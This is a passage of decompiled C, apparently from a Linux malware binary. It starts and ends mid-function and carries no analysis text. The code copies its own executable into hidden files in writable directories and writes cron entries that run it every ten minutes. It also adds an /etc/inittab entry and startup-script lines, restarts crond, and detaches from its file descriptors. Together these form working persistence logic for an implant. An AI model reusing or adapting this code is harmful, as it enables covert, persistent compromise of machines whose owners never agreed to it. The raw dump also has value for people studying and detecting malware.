  thunk_FUN_000623e0(puVar8);
LAB_00049f70:
  piVar5 = (int *)thunk_FUN_00062e90(8);
  if (piVar5 != (int *)0x0) {
    *piVar5 = iVar6;
    piVar5[1] = (int)DAT_00092254;
    DAT_00092254 = piVar5;
  }
  goto LAB_00049f8c;
}

// ---------------------------------------------------------
// Function: FUN_0004a4a4 @ 0004a4a4
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */
/* WARNING: Restarted to delay deadcode elimination for space: stack */

void FUN_0004a4a4(void)

{
  char cVar1;
  byte bVar2;
  undefined8 uVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  int iVar11;
  undefined1 *puVar12;
  undefined *puVar13;
  ulonglong *puVar14;
  uint uVar15;
  undefined *puVar16;
  int iVar17;
  uint uVar18;
  int *piVar19;
  int iVar20;
  byte bVar21;
  undefined4 *puVar22;
  int iVar23;
  undefined4 uVar24;
  char *pcVar25;
  uint3 uVar26;
  char *pcVar27;
  int iVar28;
  uint uVar29;
  bool bVar30;
  bool bVar31;
  char *pcVar32;
  char *pcVar33;
  int local_71a8;
  byte local_71a4;
  uint local_7194;
  uint local_7190 [4];
  uint local_7180;
  ulonglong local_6130 [512];
  undefined4 local_512c;
  int local_5128 [1023];
  undefined1 uStack_4129;
  undefined4 local_4128 [1023];
  char cStack_3129;
  undefined4 local_3128;
  uint local_3118;
  char cStack_2029;
  ulonglong local_2028;
  undefined2 local_2020;
  undefined2 uStack_201e;
  undefined4 uStack_201c;
  char acStack_2018 [4080];
  ulonglong local_1028;
  char cStack_1020;
  undefined6 local_101f;
  char cStack_1019;
  char cStack_1018;
  ushort uStack_1017;
  uint uStack_1015;
  undefined2 uStack_1011;
  
  iVar11 = FUN_0006b984("/proc/self/exe",local_6130,0xfff);
  if (iVar11 - 0x1000U < 0xfffff001) {
    return;
  }
  *(undefined1 *)((int)local_6130 + iVar11) = 0;
  puVar12 = (undefined1 *)FUN_0006a570(local_6130," (deleted)");
  if (puVar12 != (undefined1 *)0x0) {
    *puVar12 = 0;
  }
  if ((char)local_6130[0] != '/') {
    return;
  }
  DAT_00090de8 = '\0';
  DAT_0008fde8 = '\0';
  DAT_00092249 = 0;
  puVar13 = (undefined *)FUN_0006b8ac();
  FUN_000665b4(&local_3128,0x1000,"%s/.ofxp%u",&DAT_000140bd,puVar13);
  iVar11 = FUN_00061e70(&local_3128,0xc1,0x180);
  if (iVar11 < 0) {
    local_7190[0] = local_7190[0] & 0xffffff00;
    iVar11 = FUN_00065cbc();
    if (iVar11 != 0) {
      local_3128 = 0;
      local_1028 = local_1028 & 0xffffffff00000000;
      do {
        iVar17 = FUN_000661b8(&local_3128,&local_1028,iVar11);
        iVar23 = local_3128;
        if (iVar17 < 1) goto LAB_0004a690;
        iVar17 = FUN_0006a570(local_3128," - overlay ");
      } while ((iVar17 == 0) || (iVar17 = FUN_0006a570(iVar23,"upperdir="), iVar17 == 0));
      for (iVar20 = 0;
          ((cVar1 = *(char *)(iVar17 + 9 + iVar20), iVar28 = iVar20, cVar1 != '\0' &&
           (cVar1 != ' ' && cVar1 != ',')) && (iVar28 = 0xfff, iVar20 != 0xfff));
          iVar20 = iVar20 + 1) {
        *(char *)((int)local_7190 + iVar20) = cVar1;
      }
      *(undefined1 *)((int)local_7190 + iVar28) = 0;
LAB_0004a690:
      thunk_FUN_000623e0(iVar23);
      FUN_00065a3c(iVar11);
      if ((local_7190[0] & 0xff) != 0) {
        uVar15 = FUN_000659dc(local_7190,&local_3128);
        bVar30 = uVar15 == 0;
        if (bVar30) {
          uVar15 = local_3118 & 0xf000;
        }
        if ((bVar30 && uVar15 == 0x4000) &&
           (iVar11 = FUN_0006a0a8(local_7190), 0xffffefff < iVar11 - 0xff0U)) {
          puVar13 = (undefined *)FUN_0006b8ac();
          FUN_000665b4(&local_3128,0x1000,"%s/.ofxp%u",local_7190,puVar13);
          iVar11 = FUN_00061e70(&local_3128,0xc1,0x180);
          if (iVar11 != -1 && iVar11 + 1 < 0 == SCARRY4(iVar11,1)) {
            FUN_0006b6d4();
            FUN_0006ba34(&local_3128);
            iVar11 = FUN_000659f0(local_7190,&local_3128);
            if ((iVar11 == 0) && (local_3128 != 0x1021994)) {
              FUN_000665b4(&DAT_0008fde8,0x1000,"%s",local_7190);
              DAT_00092249 = 1;
              goto LAB_0004a9e4;
            }
          }
        }
      }
    }
    iVar11 = FUN_00065cbc();
    if (iVar11 != 0) {
      local_2028 = local_2028 & 0xffffffff00000000;
      local_4128[0] = 0;
      bVar30 = false;
      local_7194 = 0;
      bVar2 = 0;
LAB_0004a73c:
      iVar23 = FUN_000661b8(&local_2028,local_4128,iVar11);
      if (0 < iVar23) {
        local_5128[0] = 0;
        iVar23 = FUN_0006ac3c((undefined4)local_2028," ",local_5128);
        if ((((((iVar23 != 0) && (iVar23 = FUN_0006ac3c(0," ",local_5128), iVar23 != 0)) &&
              (iVar23 = FUN_0006ac3c(0," ",local_5128), iVar23 != 0)) &&
             ((iVar23 = FUN_0006ac3c(0," ",local_5128), iVar23 != 0 &&
              (pcVar25 = (char *)FUN_0006ac3c(0," ",local_5128), pcVar25 != (char *)0x0)))) &&
            (iVar23 = FUN_0006ac3c(0," ",local_5128), iVar23 != 0)) &&
           (((uVar15 = FUN_0006a0a8(pcVar25), uVar15 != 0 && (local_7194 <= uVar15)) &&
            (iVar17 = FUN_0006a160(&DAT_000140bd,pcVar25), iVar17 == 0)))) {
          cVar1 = (&DAT_000140bd)[uVar15];
          if (cVar1 != '\0' && cVar1 != '/') {
            if (uVar15 == 1) {
              cVar1 = *pcVar25;
            }
            if (uVar15 != 1 || cVar1 != '/') goto LAB_0004a73c;
          }
          FUN_000665b4(&local_1028,0x100,"%s",iVar23);
          bVar30 = false;
          local_512c = 0;
          iVar23 = FUN_0006ac3c(&local_1028,&DAT_0001527e,&local_512c);
          if (iVar23 != 0) {
            bVar30 = false;
            do {
              iVar17 = FUN_00069db4(iVar23,"ro");
              iVar23 = FUN_0006ac3c(0,&DAT_0001527e,&local_512c);
              bVar30 = (bool)(iVar17 == 0 | bVar30);
            } while (iVar23 != 0);
          }
          FUN_000665b4(&local_3128,0x1000,"%s",pcVar25);
          bVar2 = 1;
          local_7194 = uVar15;
        }
        goto LAB_0004a73c;
      }
      thunk_FUN_000623e0((undefined4)local_2028);
      FUN_00065a3c(iVar11);
      if (bVar30) {
        bVar30 = true;
      }
      if (((bool)(bVar2 & bVar30)) && (iVar11 = FUN_0004d610(&local_3128,1), iVar11 != 0)) {
        FUN_000665b4(&DAT_00090de8,0x1000,"%s",&local_3128);
        DAT_0009224a = '\x01';
        FUN_0004d590(&DAT_000140bd);
      }
    }
  }
  else {
    FUN_0006b6d4();
    FUN_0006ba34(&local_3128);
  }
LAB_0004a9e4:
  iVar11 = 0;
  DAT_00092248 = 0;
  DAT_0008ede8 = '\0';
  if ((char)local_6130[0] == '/') {
    puVar14 = (ulonglong *)FUN_0006a3cc(local_6130);
    if (puVar14 == (ulonglong *)0x0) goto LAB_0004aa94;
    if (puVar14 == local_6130) {
      iVar23 = 1;
      local_3128 = CONCAT31(local_3128._1_3_,0x2f);
    }
    else {
      iVar23 = (int)puVar14 - (int)local_6130;
      if (0x1000 < iVar23 + 1U) goto LAB_0004aa94;
      FUN_00037950(&local_3128,local_6130,iVar23);
    }
    *(undefined1 *)((int)&local_3128 + iVar23) = 0;
    uVar15 = FUN_000659dc(&local_3128,local_7190);
    bVar30 = uVar15 == 0;
    if (bVar30) {
      uVar15 = local_7180 & 0xf000;
    }
    if (((!bVar30 || uVar15 != 0x4000) ||
        (iVar23 = FUN_000659f0(&local_3128,local_7190), iVar23 != 0)) ||
       (local_7190[0] == 0x1021994)) goto LAB_0004aa94;
    puVar14 = local_6130;
LAB_0004ae1c:
    FUN_000665b4(&DAT_0008ede8,0x1000,"%s",puVar14);
LAB_0004ae20:
    DAT_00092248 = 1;
  }
  else {
LAB_0004aa94:
    do {
      uVar24 = (&DAT_00015cb4)[iVar11];
      uVar15 = FUN_000659dc(uVar24,&local_3128);
      bVar30 = uVar15 == 0;
      if (bVar30) {
        uVar15 = local_3118 & 0xf000;
      }
      if (((bVar30 && uVar15 == 0x4000) && (iVar23 = FUN_000659f0(uVar24,&local_3128), iVar23 == 0))
         && ((local_3128 != 0x1021994 &&
             (iVar23 = FUN_0006a0a8(uVar24), 0xffffefff < iVar23 - 0xff0U)))) {
        puVar16 = (undefined *)FUN_0006b8ac();
        FUN_000665b4(&local_3128,0x1000,"%s/.ofxp%u",uVar24,puVar16);
        iVar23 = FUN_00061e70(&local_3128,0xc1,0x180);
        puVar13 = puVar16;
        if (iVar23 != -1 && iVar23 + 1 < 0 == SCARRY4(iVar23,1)) {
          FUN_0006b6d4();
          FUN_0006ba34(&local_3128);
          iVar23 = FUN_0006179c(uVar24);
          if (iVar23 != 0) {
            while (iVar17 = FUN_000617ec(iVar23), iVar17 != 0) {
              puVar13 = (undefined *)(iVar17 + 0x13);
              iVar17 = FUN_0006a160(puVar13,&DAT_000124cc,4);
              if (((iVar17 == 0) &&
                  (iVar17 = FUN_000665b4(&local_3128,0x1000,"%s/%s",uVar24,puVar13),
                  puVar16 = puVar13, iVar17 < 0x1000)) &&
                 (iVar17 = FUN_0006b6ac(&local_3128,1), puVar16 = puVar13, iVar17 == 0)) {
                puVar14 = &local_1028;
                FUN_000665b4(puVar14,0x1000,"%s",&local_3128,puVar13);
                FUN_00061748(iVar23);
                goto LAB_0004ae1c;
              }
            }
            FUN_00061748(iVar23);
          }
          iVar23 = FUN_0006a0a8(uVar24);
          puVar13 = puVar16;
          if (0xffffefff < iVar23 - 0xff2U) {
            uVar10 = FUN_0006b8ac();
            puVar13 = &DAT_000124cc;
            FUN_000665b4(&local_3128,0x1000,"%s/%s%x",uVar24,&DAT_000124cc,uVar10);
            iVar23 = FUN_00061e70("/proc/self/exe",0);
            if (-1 < iVar23) {
              iVar17 = FUN_00061e70(&local_3128,0xc1,0x1ed);
              if (iVar17 == -1 || iVar17 + 1 < 0 != SCARRY4(iVar17,1)) {
                FUN_0006b6d4(iVar23);
              }
              else {
                uVar15 = 0;
                do {
                  while (uVar18 = FUN_0006b950(iVar23,local_7190,0x1000),
                        uVar18 != 0xffffffff && (int)(uVar18 + 1) < 0 == SCARRY4(uVar18,1)) {
                    bVar30 = uVar18 == 0;
                    if ((uVar18 == 0) || (uVar15 = uVar18 + uVar15, 0x800000 < uVar15))
                    goto LAB_0004ad3c;
                    uVar29 = 0;
                    do {
                      iVar20 = FUN_0006baa8(iVar17,(int)local_7190 + uVar29,uVar18 - uVar29);
                      if (iVar20 < 1) {
                        bVar30 = false;
                        if ((iVar20 != -1 && iVar20 + 1 < 0 == SCARRY4(iVar20,1)) ||
                           (piVar19 = (int *)FUN_00061db4(), *piVar19 != 4)) goto LAB_0004ad3c;
                      }
                      else {
                        uVar29 = iVar20 + uVar29;
                      }
                    } while (uVar29 < uVar18);
                  }
                  piVar19 = (int *)FUN_00061db4();
                } while (*piVar19 == 4);
                bVar30 = false;
LAB_0004ad3c:
                FUN_0006b6d4(iVar23);
                iVar23 = FUN_0006b6d4(iVar17);
                if ((((bVar30) && (iVar23 == 0)) &&
                    (iVar23 = FUN_0006548c(&local_3128,0x1ed), iVar23 == 0)) &&
                   (iVar23 = FUN_0006b6ac(&local_3128,1), iVar23 == 0)) {
                  FUN_000665b4(&DAT_0008ede8,0x1000,"%s",&local_3128);
                  goto LAB_0004ae20;
                }
                FUN_0006ba34(&local_3128);
              }
            }
          }
        }
      }
      iVar11 = iVar11 + 1;
    } while (iVar11 != 0xf);
  }
  iVar11 = 0;
  do {
    uVar24 = (&DAT_00015cf0)[iVar11];
    uVar15 = FUN_000659dc(uVar24,&local_3128);
    bVar30 = uVar15 == 0;
    if (bVar30) {
      uVar15 = local_3118 & 0xf000;
    }
    if ((bVar30 && uVar15 == 0x4000) &&
       (iVar23 = FUN_0006a0a8(uVar24), 0xffffefff < iVar23 - 0xff0U)) {
      puVar13 = (undefined *)FUN_0006b8ac();
      FUN_000665b4(&local_3128,0x1000,"%s/.ofxp%u",uVar24,puVar13);
      iVar23 = FUN_00061e70(&local_3128,0xc1,0x180);
      if (iVar23 != -1 && iVar23 + 1 < 0 == SCARRY4(iVar23,1)) {
        FUN_0006b6d4();
        FUN_0006ba34(&local_3128);
        FUN_000665b4(&local_3128,0x1000,&DAT_000124c9,uVar24,puVar13);
        iVar23 = FUN_00061e70("/proc/self/exe",0);
        if (iVar23 < 0) break;
        iVar17 = FUN_00061e70(&local_3128,0x241,0x1ed);
        if (iVar17 == -1 || iVar17 + 1 < 0 != SCARRY4(iVar17,1)) {
          FUN_0006b6d4(iVar23);
        }
        else {
          uVar15 = 0;
          do {
            while (uVar18 = FUN_0006b950(iVar23,local_7190,0x1000),
                  uVar18 != 0xffffffff && (int)(uVar18 + 1) < 0 == SCARRY4(uVar18,1)) {
              if (uVar18 == 0) {
                FUN_0006b6d4(iVar23);
                FUN_0006b6d4(iVar17);
                FUN_0006548c(&local_3128,0x1ed);
                goto LAB_0004ae64;
              }
              uVar15 = uVar18 + uVar15;
              if (0x800000 < uVar15) goto LAB_0004afc4;
              uVar29 = 0;
              do {
                iVar20 = FUN_0006baa8(iVar17,(int)local_7190 + uVar29,uVar18 - uVar29);
                if (iVar20 < 1) {
                  if ((iVar20 != -1 && iVar20 + 1 < 0 == SCARRY4(iVar20,1)) ||
                     (piVar19 = (int *)FUN_00061db4(), *piVar19 != 4)) goto LAB_0004afc4;
                }
                else {
                  uVar29 = iVar20 + uVar29;
                }
              } while (uVar29 < uVar18);
            }
            piVar19 = (int *)FUN_00061db4();
          } while (*piVar19 == 4);
LAB_0004afc4:
          FUN_0006b6d4(iVar23);
          FUN_0006b6d4(iVar17);
        }
      }
    }
LAB_0004ae64:
    iVar11 = iVar11 + 1;
  } while (iVar11 != 4);
  if (DAT_0008ede8 == '\0') {
    FUN_000665b4(&DAT_0008ede8,0x1000,"%s",local_6130,puVar13);
  }
  pcVar32 = &DAT_0008ede8;
  pcVar33 = &DAT_0008ede8;
  FUN_000665b4(&local_3128,0x1040,"[ -x %s ] || cp /dev/shm/.ofx %s 2>/dev/null; %s",&DAT_0008ede8,
               &DAT_0008ede8,&DAT_0008ede8);
  uVar15 = FUN_0006a0a8(&local_3128);
  pcVar25 = &DAT_0008ede8;
  if (uVar15 < 900) {
    pcVar25 = (char *)&local_3128;
  }
  FUN_000665b4(local_7190,0x1060,"%s",pcVar25,pcVar32,pcVar33);
  iVar11 = FUN_0006a160("/var/spool/cron/crontabs","/etc/",5);
  if ((iVar11 == 0) && (DAT_0008fde8 != '\0')) {
    pcVar32 = "/var/spool/cron/crontabs";
    FUN_000665b4(&local_1028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/var/spool/cron/crontabs",pcVar33);
  }
  else {
    local_1028._0_1_ = s__var_spool_cron_crontabs_00015900[0];
    local_1028._1_1_ = s__var_spool_cron_crontabs_00015900[1];
    local_1028._2_1_ = s__var_spool_cron_crontabs_00015900[2];
    local_1028._3_1_ = s__var_spool_cron_crontabs_00015900[3];
    local_1028._4_1_ = s__var_spool_cron_crontabs_00015900[4];
    local_1028._5_1_ = s__var_spool_cron_crontabs_00015900[5];
    local_1028._6_1_ = s__var_spool_cron_crontabs_00015900[6];
    local_1028._7_1_ = s__var_spool_cron_crontabs_00015900[7];
    cStack_1020 = s__var_spool_cron_crontabs_00015900[8];
    local_101f = (undefined6)s__var_spool_cron_crontabs_00015900._9_7_;
    cStack_1019 = SUB71(s__var_spool_cron_crontabs_00015900._9_7_,6);
    cStack_1018 = s__var_spool_cron_crontabs_00015900[0x10];
    uStack_1017 = (ushort)s__var_spool_cron_crontabs_00015900._17_8_;
    uStack_1015 = SUB84(s__var_spool_cron_crontabs_00015900._17_8_,2);
    uStack_1011 = SUB82(s__var_spool_cron_crontabs_00015900._17_8_,6);
  }
  uVar15 = FUN_000659dc(&local_1028,&local_3128);
  bVar30 = uVar15 == 0;
  if (bVar30) {
    uVar15 = local_3118 & 0xf000;
  }
  if ((!bVar30 || uVar15 != 0x4000) &&
     (uVar15 = FUN_0006a0a8(&local_1028), 0xfffff000 < uVar15 - 0x1000)) {
    FUN_00037950(&local_3128,&local_1028,uVar15 + 1);
    if (1 < uVar15) {
      uVar18 = 1;
      do {
        if (*(char *)((int)&local_3128 + uVar18) == '/') {
          *(undefined1 *)((int)&local_3128 + uVar18) = 0;
          iVar11 = FUN_000659b0(&local_3128);
          if ((iVar11 != 0) && (piVar19 = (int *)FUN_00061db4(), *piVar19 != 0x11))
          goto LAB_0004b1fc;
          *(undefined1 *)((int)&local_3128 + uVar18) = 0x2f;
        }
        uVar18 = uVar18 + 1;
      } while (uVar15 != uVar18);
    }
    FUN_000659b0(&local_3128);
  }
LAB_0004b1fc:
  iVar11 = FUN_0006a160("/var/spool/cron","/etc/",5);
  if ((iVar11 == 0) && (DAT_0008fde8 != '\0')) {
    pcVar32 = "/var/spool/cron";
    FUN_000665b4(&local_1028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/var/spool/cron");
  }
  else {
    local_1028._0_1_ = s__var_spool_cron_00015940[0];
    local_1028._1_1_ = s__var_spool_cron_00015940[1];
    local_1028._2_1_ = s__var_spool_cron_00015940[2];
    local_1028._3_1_ = s__var_spool_cron_00015940[3];
    local_1028._4_1_ = s__var_spool_cron_00015940[4];
    local_1028._5_1_ = s__var_spool_cron_00015940[5];
    local_1028._6_1_ = s__var_spool_cron_00015940[6];
    local_1028._7_1_ = s__var_spool_cron_00015940[7];
    cStack_1020 = (char)s__var_spool_cron_00015940._8_8_;
    local_101f = SUB86(s__var_spool_cron_00015940._8_8_,1);
    cStack_1019 = SUB81(s__var_spool_cron_00015940._8_8_,7);
  }
  uVar15 = FUN_000659dc(&local_1028,&local_3128);
  bVar30 = uVar15 == 0;
  if (bVar30) {
    uVar15 = local_3118 & 0xf000;
  }
  if ((!bVar30 || uVar15 != 0x4000) &&
     (uVar15 = FUN_0006a0a8(&local_1028), 0xfffff000 < uVar15 - 0x1000)) {
    FUN_00037950(&local_3128,&local_1028,uVar15 + 1);
    if (1 < uVar15) {
      uVar18 = 1;
      do {
        if (*(char *)((int)&local_3128 + uVar18) == '/') {
          *(undefined1 *)((int)&local_3128 + uVar18) = 0;
          iVar11 = FUN_000659b0(&local_3128);
          if ((iVar11 != 0) && (piVar19 = (int *)FUN_00061db4(), *piVar19 != 0x11))
          goto LAB_0004b33c;
          *(undefined1 *)((int)&local_3128 + uVar18) = 0x2f;
        }
        uVar18 = uVar18 + 1;
      } while (uVar15 != uVar18);
    }
    FUN_000659b0(&local_3128);
  }
LAB_0004b33c:
  iVar11 = FUN_0006a160("/etc/crontabs","/etc/",5);
  if ((iVar11 == 0) && (DAT_0008fde8 != '\0')) {
    pcVar32 = "/etc/crontabs";
    FUN_000665b4(&local_1028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/crontabs");
  }
  else {
    local_1028 = CONCAT26(s__etc_crontabs_00015920._6_2_,s__etc_crontabs_00015920._0_6_);
    *(ulonglong *)((uint)&local_1028 | 6) =
         CONCAT62(s__etc_crontabs_00015920._8_6_,s__etc_crontabs_00015920._6_2_);
  }
  uVar15 = FUN_000659dc(&local_1028,&local_3128);
  bVar30 = uVar15 == 0;
  if (bVar30) {
    uVar15 = local_3118 & 0xf000;
  }
  if ((!bVar30 || uVar15 != 0x4000) &&
     (uVar15 = FUN_0006a0a8(&local_1028), 0xfffff000 < uVar15 - 0x1000)) {
    FUN_00037950(&local_3128,&local_1028,uVar15 + 1);
    if (1 < uVar15) {
      uVar18 = 1;
      do {
        if (*(char *)((int)&local_3128 + uVar18) == '/') {
          *(undefined1 *)((int)&local_3128 + uVar18) = 0;
          iVar11 = FUN_000659b0(&local_3128);
          if ((iVar11 != 0) && (piVar19 = (int *)FUN_00061db4(), *piVar19 != 0x11))
          goto LAB_0004b490;
          *(undefined1 *)((int)&local_3128 + uVar18) = 0x2f;
        }
        uVar18 = uVar18 + 1;
      } while (uVar15 != uVar18);
    }
    FUN_000659b0(&local_3128);
  }
LAB_0004b490:
  FUN_000665b4(&local_3128,0x1060,"\n*/10 * * * * %s >/dev/null 2>&1\n",local_7190,pcVar32);
  iVar11 = 0;
  bVar2 = 0;
  do {
    pcVar27 = (char *)(&DAT_00015d00)[-iVar11];
    iVar23 = FUN_0006a160(pcVar27,"/etc/",5);
    pcVar25 = "%s";
    pcVar33 = pcVar27;
    if ((iVar23 == 0) && (DAT_0008fde8 != '\0')) {
      pcVar25 = "%s%s";
      pcVar33 = &DAT_0008fde8;
      pcVar32 = pcVar27;
    }
    FUN_000665b4(&local_2028,0x1000,pcVar25,pcVar33,pcVar32);
    puVar14 = (ulonglong *)FUN_0006a3cc(&local_2028);
    if (puVar14 != (ulonglong *)0x0) {
      if (puVar14 == &local_2028) {
        iVar23 = 1;
        local_4128[0] = CONCAT31(local_4128[0]._1_3_,0x2f);
      }
      else {
        iVar23 = (int)puVar14 - (int)&local_2028;
        if (0x1000 < iVar23 + 1U) goto LAB_0004b4dc;
        FUN_00037950(local_4128,&local_2028,iVar23);
      }
      *(undefined1 *)((int)local_4128 + iVar23) = 0;
      iVar23 = FUN_000659dc(local_4128,&local_1028);
      if ((iVar23 == 0) && ((uStack_1017 & 0xf0) == 0x40)) {
        iVar23 = FUN_0006a0a8(local_4128);
        if (0xffffefff < iVar23 - 0xff0U) {
          pcVar32 = (char *)FUN_0006b8ac();
          FUN_000665b4(&local_1028,0x1000,"%s/.ofxp%u",local_4128,pcVar32);
          iVar23 = FUN_00061e70(&local_1028,0xc1,0x180);
          if (iVar23 != -1 && iVar23 + 1 < 0 == SCARRY4(iVar23,1)) {
            FUN_0006b6d4();
            FUN_0006ba34(&local_1028);
            iVar23 = FUN_000659f0(local_4128,&local_1028);
            if (((iVar23 == 0) && ((int)local_1028 != 0x1021994)) &&
               (iVar23 = FUN_0004d75c(&local_2028,&local_3128,0x180), iVar23 != 0)) {
              iVar23 = FUN_0004d8e4("crond");
              bVar2 = 1;
              if ((iVar23 == 0) && (iVar23 = FUN_0004d8e4(&DAT_00013085), iVar23 == 0)) {
                pcVar25 = "/usr/sbin/crond";
                iVar23 = FUN_0006b6ac("/usr/sbin/crond",1);
                iVar17 = 0;
                if (iVar23 != 0) {
                  pcVar25 = "/sbin/crond";
                  iVar23 = FUN_0006b6ac("/sbin/crond",1);
                  if (iVar23 != 0) {
                    pcVar25 = "/usr/bin/crond";
                    iVar23 = FUN_0006b6ac("/usr/bin/crond",1);
                    if (iVar23 != 0) {
                      pcVar25 = "/bin/crond";
                      iVar17 = FUN_0006b6ac("/bin/crond",1);
                      if (iVar17 != 0) {
                        pcVar25 = (char *)0x0;
                        iVar17 = 1;
                      }
                    }
                  }
                }
                iVar23 = FUN_00064d00();
                if (iVar23 == 0) {
                  FUN_0006b9b4();
                  uVar15 = FUN_00061e70("/dev/null",2);
                  if (-1 < (int)uVar15) {
                    FUN_0006b720(uVar15,0);
                    FUN_0006b720(uVar15,1);
                    FUN_0006b720(uVar15,2);
                    if (2 < uVar15) {
                      FUN_0006b6d4(uVar15);
                    }
                  }
                  FUN_0006b6d4(3);
                  FUN_0006b6d4(4);
                  FUN_0006b6d4(5);
                  FUN_0006b6d4(6);
                  FUN_0006b6d4(7);
                  FUN_0006b6d4(8);
                  FUN_0006b6d4(9);
                  FUN_0006b6d4(10);
                  FUN_0006b6d4(0xb);
                  FUN_0006b6d4(0xc);
                  FUN_0006b6d4(0xd);
                  FUN_0006b6d4(0xe);
                  FUN_0006b6d4(0xf);
                  FUN_0006b6d4(0x10);
                  FUN_0006b6d4(0x11);
                  FUN_0006b6d4(0x12);
                  FUN_0006b6d4(0x13);
                  FUN_0006b6d4(0x14);
                  FUN_0006b6d4(0x15);
                  FUN_0006b6d4(0x16);
                  FUN_0006b6d4(0x17);
                  FUN_0006b6d4(0x18);
                  FUN_0006b6d4(0x19);
                  FUN_0006b6d4(0x1a);
                  FUN_0006b6d4(0x1b);
                  FUN_0006b6d4(0x1c);
                  FUN_0006b6d4(0x1d);
                  FUN_0006b6d4(0x1e);
                  FUN_0006b6d4(0x1f);
                  FUN_0006b6d4(0x20);
                  FUN_0006b6d4(0x21);
                  FUN_0006b6d4(0x22);
                  FUN_0006b6d4(0x23);
                  FUN_0006b6d4(0x24);
                  FUN_0006b6d4(0x25);
                  FUN_0006b6d4(0x26);
                  FUN_0006b6d4(0x27);
                  FUN_0006b6d4(0x28);
                  FUN_0006b6d4(0x29);
                  FUN_0006b6d4(0x2a);
                  FUN_0006b6d4(0x2b);
                  FUN_0006b6d4(0x2c);
                  FUN_0006b6d4(0x2d);
                  FUN_0006b6d4(0x2e);
                  FUN_0006b6d4(0x2f);
                  FUN_0006b6d4(0x30);
                  FUN_0006b6d4(0x31);
                  FUN_0006b6d4(0x32);
                  FUN_0006b6d4(0x33);
                  FUN_0006b6d4(0x34);
                  FUN_0006b6d4(0x35);
                  FUN_0006b6d4(0x36);
                  FUN_0006b6d4(0x37);
                  FUN_0006b6d4(0x38);
                  FUN_0006b6d4(0x39);
                  FUN_0006b6d4(0x3a);
                  FUN_0006b6d4(0x3b);
                  FUN_0006b6d4(0x3c);
                  FUN_0006b6d4(0x3d);
                  FUN_0006b6d4(0x3e);
                  FUN_0006b6d4(0x3f);
                  if (iVar17 == 0) {
                    FUN_00064bec(pcVar25,pcVar25,&DAT_0001415b,local_4128,0);
                  }
                  else {
                    iVar11 = FUN_0006b6ac("/bin/busybox",1);
                    if (iVar11 == 0) {
                      FUN_00064bec("/bin/busybox","busybox","crond",&DAT_0001415b,local_4128,0);
                    }
                  }
                  software_interrupt(0);
                  do {
                    software_interrupt(0);
                  } while( true );
                }
              }
            }
          }
        }
      }
    }
LAB_0004b4dc:
    iVar11 = iVar11 + -1;
  } while (iVar11 != -3);
  if (DAT_0008fde8 == '\0') {
    local_1028 = CONCAT35(s__etc_inittab_000159d8._5_3_,s__etc_inittab_000159d8._0_5_);
    *(ulonglong *)((uint)&local_1028 | 5) =
         CONCAT53(s__etc_inittab_000159d8._8_5_,s__etc_inittab_000159d8._5_3_);
  }
  else {
    pcVar32 = "/etc/inittab";
    FUN_000665b4(&local_1028,0x1000,&DAT_00012b05,&DAT_0008fde8,"/etc/inittab");
  }
  puVar14 = (ulonglong *)FUN_0006a3cc(&local_1028);
  bVar9 = 0;
  if (puVar14 != (ulonglong *)0x0) {
    if (puVar14 == &local_1028) {
      iVar11 = 1;
      local_2028 = CONCAT71(local_2028._1_7_,'/');
    }
    else {
      iVar11 = (int)puVar14 - (int)&local_1028;
      if (0x1000 < iVar11 + 1U) goto LAB_0004bb14;
      FUN_00037950(&local_2028,&local_1028,iVar11);
    }
    bVar9 = 0;
    *(undefined1 *)((int)&local_2028 + iVar11) = 0;
    uVar15 = FUN_000659dc(&local_2028,&local_3128);
    bVar30 = uVar15 == 0;
    if (bVar30) {
      uVar15 = local_3118 & 0xf000;
    }
    if ((bVar30 && uVar15 == 0x4000) &&
       (iVar11 = FUN_0006a0a8(&local_2028), 0xffffefff < iVar11 - 0xff0U)) {
      pcVar32 = (char *)FUN_0006b8ac();
      FUN_000665b4(&local_3128,0x1000,"%s/.ofxp%u",&local_2028,pcVar32);
      iVar11 = FUN_00061e70(&local_3128,0xc1,0x180);
      if (iVar11 != -1 && iVar11 + 1 < 0 == SCARRY4(iVar11,1)) {
        FUN_0006b6d4();
        FUN_0006ba34(&local_3128);
        FUN_000665b4(&local_3128,0x1028,"\n::once:%s >/dev/null 2>&1 &\n",&DAT_0008ede8,pcVar32);
        bVar9 = FUN_0004d75c(&local_1028,&local_3128,0x1a4);
      }
    }
  }
LAB_0004bb14:
  FUN_000665b4(&local_3128,0x1028,"\n%s >/dev/null 2>&1 &\n",&DAT_0008ede8,pcVar32);
  iVar11 = 0;
  bVar21 = 0;
  bVar30 = true;
  do {
    bVar31 = bVar30;
    pcVar25 = "%s";
    pcVar33 = (char *)(&DAT_00015d0c)[iVar11];
    if (DAT_0008fde8 != '\0') {
      pcVar25 = "%s%s";
      pcVar33 = &DAT_0008fde8;
      pcVar32 = (char *)(&DAT_00015d0c)[iVar11];
    }
    FUN_000665b4(&local_2028,0x1000,pcVar25,pcVar33,pcVar32);
    puVar14 = (ulonglong *)FUN_0006a3cc(&local_2028);
    if (puVar14 != (ulonglong *)0x0) {
      if (puVar14 == &local_2028) {
        iVar11 = 1;
        local_4128[0] = CONCAT31(local_4128[0]._1_3_,0x2f);
      }
      else {
        iVar11 = (int)puVar14 - (int)&local_2028;
        if (0x1000 < iVar11 + 1U) goto LAB_0004bb84;
        FUN_00037950(local_4128,&local_2028,iVar11);
      }
      *(undefined1 *)((int)local_4128 + iVar11) = 0;
      iVar11 = FUN_000659dc(local_4128,&local_1028);
      if (((iVar11 == 0) && ((uStack_1017 & 0xf0) == 0x40)) &&
         (iVar11 = FUN_0006a0a8(local_4128), 0xffffefff < iVar11 - 0xff0U)) {
        pcVar32 = (char *)FUN_0006b8ac();
        FUN_000665b4(&local_1028,0x1000,"%s/.ofxp%u",local_4128,pcVar32);
        iVar11 = FUN_00061e70(&local_1028,0xc1,0x180);
        if (iVar11 != -1 && iVar11 + 1 < 0 == SCARRY4(iVar11,1)) {
          FUN_0006b6d4();
          FUN_0006ba34(&local_1028);
          iVar11 = FUN_0006b6ac(&local_2028,0);
          if (iVar11 == 0) {
            iVar11 = FUN_0004da10(&local_2028,&local_1028);
            if (iVar11 != 0) {
              iVar23 = FUN_0006a570(iVar11,&DAT_000124cc);
